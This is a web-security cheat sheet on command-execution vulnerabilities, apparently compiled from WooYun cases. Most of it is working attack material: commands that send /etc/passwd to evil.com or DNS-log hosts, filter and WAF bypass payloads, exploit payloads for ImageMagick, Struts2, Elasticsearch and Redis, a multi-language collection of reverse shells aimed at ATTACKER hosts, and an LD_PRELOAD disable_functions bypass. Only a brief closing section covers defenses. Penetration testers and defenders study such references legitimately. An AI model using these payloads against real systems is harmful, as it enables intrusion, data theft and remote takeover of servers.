# Web Security-Command Execution (RCE)

> Source: WooYun Vulnerability Database (6,826 RCE cases) | Extracted from web-injection.md

## III. Command Execution

### 3.1 The Nature of the Vulnerability

```
User input(data) -> Unsanitized concatenation-> enters the system command/code execution context-> OS instruction execution
```

**Core Formula**: Command execution = Data flow pollution + Execution context (Shell/code/expression)

### 3.2 Detection Methods

#### High-Frequency Entry Points

| Entry Type | Proportion | Typical Scenario |
|---------|------|---------|
| File Operations | 68% | Upload, read, and decompress |
| System command function | 62% | exec/system/shell_exec |
| Struts2 Framework | 50% | OGNL Expression Injection |
| SSRF | 30% | URL parameter transmission |
| ping command | 26% | Network diagnostic functions |
| Image Processing | 24% | ImageMagick |
| Java deserialization | 20% | WebLogic/JBoss |

#### Command concatenation operator

| Symbol | Meaning | Execution logic |
|------|------|---------|
| `;` | Separator | Execute sequentially, regardless of the result of the previous command |
| `\|` | Pipeline | Previous output as subsequent input |
| `` ` `` / `$` | Command substitution | Executes an internal command and returns the result |
| `\|\|` | Logical OR | The latter condition is executed only if the former fails |
| `&&` | Logical AND | The subsequent action is executed only if the preceding action succeeds |
| `%0a` / `%0d%0a` | Line break | URL-encoded line-separator |

#### Non-echo Detection

```bash
# DNSLogbesides
ping `whoami`.xxxxx.ceye.io
curl http://`whoami`.xxxxx.ceye.io

# HTTPbesides
curl https://evil.com/?d=`cat /etc/passwd | base64 | tr '\n' '-'`
curl -X POST -d "data=$(cat /etc/passwd)" https://evil.com/c

# time delay
sleep 5
ping -c 5 127.0.0.1

# Writing a file to a web directory
echo "test" > /var/www/html/proof.txt
```

### 3.3 Bypass Techniques

#### Bypassing whitespace

```bash
cat${IFS}/etc/passwd          # ${IFS} Internal field separator
cat$IFS$9/etc/passwd          # The position parameter is empty ($9).
cat%09/etc/passwd             # Tabtab
cat</etc/passwd               # redirect operator
{cat,/etc/passwd}             # Brace expansion
```

#### Keyword Bypassing

```bash
# Separated by quotation marks/backslashes
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd

# Variable concatenation
a=c;b=at;$a$b /etc/passwd

# asterisk wildcard
/bin/ca* /etc/passwd
/bin/c?t /etc/passwd
/???/??t /etc/passwd
```

#### Replacing the `cat` command

```bash
tac  head  tail  more  less  nl  sort  uniq  od -c  xxd  base64  rev  paste
```

#### Encoding Bypassing

```bash
# Base64
echo "Y2F0IC9ldGMvcGFzc3dk" | base64 -d | bash
bash -c "$(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)"

# Hex
echo -e "\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64" | bash
$(printf "\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64")
```

### 3.4 Exploit Chains and Payloads

#### Framework/Component Vulnerability Payloads

**ImageMagick (CVE-2016-3714)**:

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/"|bash -i >& /dev/tcp/ATTACKER/8080 0>&1 &")'
pop graphic-context
```

**Struts2 S2-045**:

```
Content-Type: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Test',123*123)}.multipart/form-data
```

**Struts2 OGNL Arbitrary Command Execution**:

```
${(#_memberAccess["allowStaticMethodAccess"]=true,#a=@java.lang.Runtime@getRuntime().exec('whoami').getInputStream(),#b=new java.io.InputStreamReader(#a),#c=new java.io.BufferedReader(#b),#d=new char[50000],#c.read(#d),#out=@org.apache.struts2.ServletActionContext@getResponse().getWriter(),#out.println(#d),#out.close())}
```

**Bypassing the Elasticsearch Groovy sandbox**:

```json
{"size":1,"script_fields":{"x":{"script":"java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"}}}
```

**Redis unauthenticated write access to SSH public keys/Crontab**:

```bash
redis-cli -h target
config set dir /root/.ssh && config set dbfilename authorized_keys
set x "\n\nssh-rsa AAAA...\n\n" && save
# or write crontab
config set dir /var/spool/cron && config set dbfilename root
set x "\n\n*/1 * * * * /bin/bash -i >& /dev/tcp/attacker/8080 0>&1\n\n" && save
```

#### Reverse Shell Collection

```bash
# Bash
bash -i >& /dev/tcp/ATTACKER/PORT 0>&1

# Python
python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"]);'

# Perl
perl -e 'use Socket;$i="ATTACKER";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# PHP
php -r '$sock=fsockopen("ATTACKER",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'

# NC without-e parameter
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER PORT >/tmp/f

# PowerShell (Windows)
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER",PORT);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII).GetBytes($r),0,$r.Length)}
```

#### PHP Dangerous Function Hierarchy

| Level | Function | Capability |
|-----|------|-----|
| L1 Code Level | `eval`, `assert(PHP5)`, `create_function`, `preg_replace(/e)` | PHP code execution |
| L2 Shell level | `system`, `passthru`, `shell_exec`, backticks | System commands are echoed |
| L3 Process Level | `exec`, `popen`, `proc_open`, `pcntl_exec` | Subprocess execution |
| L4 callback level | `call_user_func`, `array_map` | Indirect function call |

#### PHP WAF Bypass Techniques

```php
// String concatenation
$func = 'sys'.'tem'; $func('whoami');
// variable function
$a='sys';$b='tem';($a.$b)('whoami');
// Code obfuscation
base64_decode('c3lzdGVt')           // system
str_rot13('flfgrz')                 // system
chr(115).chr(121).chr(115).chr(116).chr(101).chr(109) // system
// String operations
strrev('metsys')('whoami');
implode('',array('s','y','s','t','e','m'))('whoami');
```

#### Bypassing `disable_functions`

| Method | Principle | Conditions |
|-----|------|-----|
| LD_PRELOAD | Hijacks system library functions; calling `mail` triggers the loading of the malicious `.so` file | The `.so` file can be uploaded; `so + mail` is usable |
| Shellshock | Bash <= 4.3 environment variable injection | Old versions of Bash |
| Apache Mod_CGI |.htaccess configuration for CGI execution | Apache + AllowOverride |
| PHP-FPM/FastCGI | Modify PHP configuration to execute code | Accessible FPM port/SSRF |
| ImageMagick | Delegate function command execution | Using IM to process images |
| Windows COM | WScript.Shell component | Windows + COM extensions |

The core functionality of LD_PRELOAD utilizes**:

```php
// Uploads a malicious.so file (which hijacks the geteuid function and internally calls system()).
putenv("LD_PRELOAD=/tmp/exploit.so");
mail("a@a.com","test","test");  // mail() starts the sendmail process-> loads the.so file-> executes the command.
```

### 3.5 Defensive Measures

```php
// Best practices: whitelist validation + escapeshellarg
if (filter_var($_GET['ip'], FILTER_VALIDATE_IP)) {
    system("ping " . escapeshellarg($_GET['ip']));
}
```

- Avoid directly invoking system commands; use built-in language functions instead.
- Parametric execution (array parameter passing): string concatenation is prohibited.
- `escapeshellarg` + `escapeshellcmd` escape sequence
- Whitelist validation input + type checking
- `disable_functions` Disable dangerous functions (note: be aware of the risk of bypassing these restrictions)
- Run the web service with the principle of least privilege + container/chroot isolation
- Update framework components promptly (Struts2/WebLogic/ImageMagick, etc.)

---

